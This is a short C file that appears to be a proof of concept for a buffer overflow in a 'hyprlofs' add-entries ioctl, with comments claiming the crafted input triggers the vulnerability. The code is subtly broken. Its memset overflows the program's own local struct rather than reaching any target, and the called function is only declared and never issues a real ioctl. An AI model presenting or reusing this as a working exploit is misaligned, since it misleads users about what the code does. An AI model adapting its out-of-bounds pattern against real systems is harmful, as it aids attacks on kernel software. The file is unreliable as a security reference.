#include <stdio.h>
#include <string.h>

#define MAX_PATH_LEN 256

struct hyprlofs_add_entries {
    char path[MAX_PATH_LEN];
    int entry_count;
};

int ioctl_add_entries(int fd, struct hyprlofs_add_entries *entries);

int main() {
    struct hyprlofs_add_entries entries;
    // Crafting an input that exceeds the buffer size
    memset(entries.path, 'A', MAX_PATH_LEN + 10); // Overflowing the buffer
    entries.path[MAX_PATH_LEN - 1] = '\0'; // Null terminate
    entries.entry_count = 1;

    // This should trigger the vulnerability
    ioctl_add_entries(0, &entries);
    return 0;
}
